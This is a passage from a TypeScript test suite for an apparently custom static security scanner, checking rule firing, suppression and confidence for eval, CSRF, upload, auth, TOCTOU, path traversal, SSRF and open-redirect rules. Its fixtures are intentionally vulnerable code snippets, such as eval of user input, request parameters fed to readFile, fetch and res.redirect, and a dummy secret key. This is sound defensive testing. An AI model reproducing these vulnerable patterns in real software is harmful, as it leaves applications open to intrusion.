      const code = 'const data = eval(userInput)'
      const result = await scanCode('examples/demo/app.ts', code, 'typescript')
      const hits = issuesForRule(result.issues, 'eval-usage')
      expect(hits.length).toBeGreaterThanOrEqual(1)
    })

    it('C11: /docs/ path also classified as example directory', async () => {
      const code = [
        'console.log("debug output")',
        'var x = 1',
      ].join('\n')
      const result = await scanCode('docs/tutorial/app.ts', code, 'typescript')
      const nonSecurityHits = result.issues.filter(
        i => i.file === 'docs/tutorial/app.ts' && i.category !== 'security',
      )
      expect(nonSecurityHits).toHaveLength(0)
    })
  })

  describe('Dynamic Confidence', () => {
    it('C12: config file boosts secret detection confidence', async () => {
      const code = 'const secret = "sk_test_FAKE00000000000000000000000"'
      const resultConfig = await scanCode('src/app.config.ts', code, 'typescript')
      const resultNormal = await scanCode('src/app.ts', code, 'typescript')
      const configHits = resultConfig.issues.filter(
        i => i.file === 'src/app.config.ts' && /secret|password/i.test(i.ruleId),
      )
      const normalHits = resultNormal.issues.filter(
        i => i.file === 'src/app.ts' && /secret|password/i.test(i.ruleId),
      )
      if (configHits.length > 0 && normalHits.length > 0) {
        const order: Record<string, number> = { high: 0, medium: 1, low: 2 }
        const configConf = order[configHits[0].confidence ?? 'medium']
        const normalConf = order[normalHits[0].confidence ?? 'medium']
        expect(configConf).toBeLessThanOrEqual(normalConf)
      }
    })

    it('C13: test file downgrades confidence', async () => {
      const code = 'const data = eval(input)'
      const resultTest = await scanCode('src/__tests__/eval.test.ts', code, 'typescript')
      const resultNormal = await scanCode('src/eval.ts', code, 'typescript')
      const testHits = issuesForRule(resultTest.issues, 'eval-usage')
      const normalHits = issuesForRule(resultNormal.issues, 'eval-usage')
      if (testHits.length > 0 && normalHits.length > 0) {
        const order: Record<string, number> = { high: 0, medium: 1, low: 2 }
        const testConf = order[testHits[0].confidence ?? 'medium']
        const normalConf = order[normalHits[0].confidence ?? 'medium']
        expect(testConf).toBeGreaterThanOrEqual(normalConf)
      }
    })
  })
})

// ============================================================================
// D. Enhanced Composite Engine (Phase 5)
// ============================================================================

describe('Phase 5: Enhanced Composite Engine', () => {
  describe('mustNotContain', () => {
    it('D1: CSRF suppressed when csurf import present', async () => {
      const code = [
        "const express = require('express')",
        "const csrf = require('csurf')",
        'const app = express()',
        "app.post('/transfer', (req, res) => { transfer(req.body.amount) })",
      ].join('\n')
      const result = await scanCode('src/routes.ts', code, 'typescript')
      const hits = issuesForRule(result.issues, 'composite-csrf-missing-express')
      expect(hits).toHaveLength(0)
    })

    it('D2: upload rule suppressed when fileFilter present', async () => {
      const code = [
        "const multer = require('multer')",
        'const upload = multer({ dest: "uploads/", fileFilter: check })',
        "app.post('/up', upload.single('file'), handler)",
      ].join('\n')
      const result = await scanCode('src/upload.ts', code, 'typescript')
      const hits = issuesForRule(result.issues, 'composite-file-upload-no-validation')
      expect(hits).toHaveLength(0)
    })

    it('D3: auth rule suppressed when requireAuth present', async () => {
      const code = [
        "const router = require('express').Router()",
        "router.get('/users', requireAuth, (req, res) => { res.json(users) })",
      ].join('\n')
      const result = await scanCode('src/routes.ts', code, 'typescript')
      const hits = issuesForRule(result.issues, 'composite-missing-auth-express-route')
      expect(hits).toHaveLength(0)
    })

    it('D4: mass assignment suppressed when .pick() present', async () => {
      const code = [
        "app.post('/users', async (req, res) => {",
        "  const data = _.pick(req.body, ['name', 'email'])",
        '  const user = await User.create(req.body)',
        '  res.json(user)',
        '})',
      ].join('\n')
      const result = await scanCode('src/routes.ts', code, 'typescript')
      const hits = issuesForRule(result.issues, 'composite-mass-assignment-orm')
      expect(hits).toHaveLength(0)
    })
  })

  describe('sourceBeforeSink', () => {
    it('D5: TOCTOU fires when check appears before file operation', async () => {
      const code = [
        "const fs = require('fs')",
        'if (fs.existsSync(path)) {',
        '  const data = fs.readFileSync(path)',
        '  process(data)',
        '}',
      ].join('\n')
      const result = await scanCode('src/io.ts', code, 'typescript')
      const hits = issuesForRule(result.issues, 'composite-toctou-file-check')
      expect(hits.length).toBeGreaterThanOrEqual(1)
    })

    it('D6: TOCTOU does NOT fire when operation before check', async () => {
      const code = [
        "const fs = require('fs')",
        'const data = fs.readFileSync(path)',
        'if (fs.existsSync(path)) {',
        "  console.log('file existed')",
        '}',
      ].join('\n')
      const result = await scanCode('src/io.ts', code, 'typescript')
      const hits = issuesForRule(result.issues, 'composite-toctou-file-check')
      expect(hits).toHaveLength(0)
    })

    it('D7: path-traversal fires when req.params before readFile', async () => {
      const code = [
        "app.get('/file/:name', async (req, res) => {",
        '  const name = req.params.name',
        "  const data = await readFile('./uploads/' + name)",
        '  res.send(data)',
        '})',
      ].join('\n')
      const result = await scanCode('src/routes.ts', code, 'typescript')
      const hits = issuesForRule(result.issues, 'composite-path-traversal-req')
      expect(hits.length).toBeGreaterThanOrEqual(1)
    })
  })

  describe('maxLineDistance', () => {
    it('D8: SSRF fires when req.query and fetch close together', async () => {
      const code = [
        "app.get('/proxy', async (req, res) => {",
        '  const url = req.query.url',
        '  const response = await fetch(url)',
        '  res.json(await response.json())',
        '})',
      ].join('\n')
      const result = await scanCode('src/proxy.ts', code, 'typescript')
      const hits = issuesForRule(result.issues, 'composite-ssrf')
      expect(hits.length).toBeGreaterThanOrEqual(1)
      expect(hits[0].cwe).toBe('CWE-918')
    })

    it('D9: SSRF suppressed when patterns far apart (>50 lines)', async () => {
      const lines = [
        'app.get("/proxy", async (req, res) => {',
        '  const url = req.query.url',
      ]
      for (let i = 0; i < 55; i++) {
        lines.push(`  const x${i} = ${i}`)
      }
      lines.push('  const response = await fetch(url)')
      lines.push('  res.json(await response.json())')
      lines.push('})')
      const code = lines.join('\n')
      const result = await scanCode('src/proxy.ts', code, 'typescript')
      const hits = issuesForRule(result.issues, 'composite-ssrf')
      expect(hits).toHaveLength(0)
    })

    it('D10: open redirect fires when patterns close', async () => {
      const code = [
        "app.get('/redirect', (req, res) => {",
        '  const target = req.query.url',
        '  res.redirect(target)',
        '})',
      ].join('\n')
      const result = await scanCode('src/auth.ts', code, 'typescript')
      const hits = issuesForRule(result.issues, 'composite-open-redirect-response')
      expect(hits.length).toBeGreaterThanOrEqual(1)
    })

    it('D11: open redirect suppressed when patterns far apart (>15 lines)', async () => {
      const lines = [
        'app.get("/redirect", (req, res) => {',
        '  const target = req.query.url',
      ]
      for (let i = 0; i < 20; i++) {
        lines.push(`  const x${i} = ${i}`)
      }
      lines.push('  res.redirect(target)')
      lines.push('})')
      const code = lines.join('\n')
      const result = await scanCode('src/auth.ts', code, 'typescript')
      const hits = issuesForRule(result.issues, 'composite-open-redirect-response')
      expect(hits).toHaveLength(0)
    })
  })
})
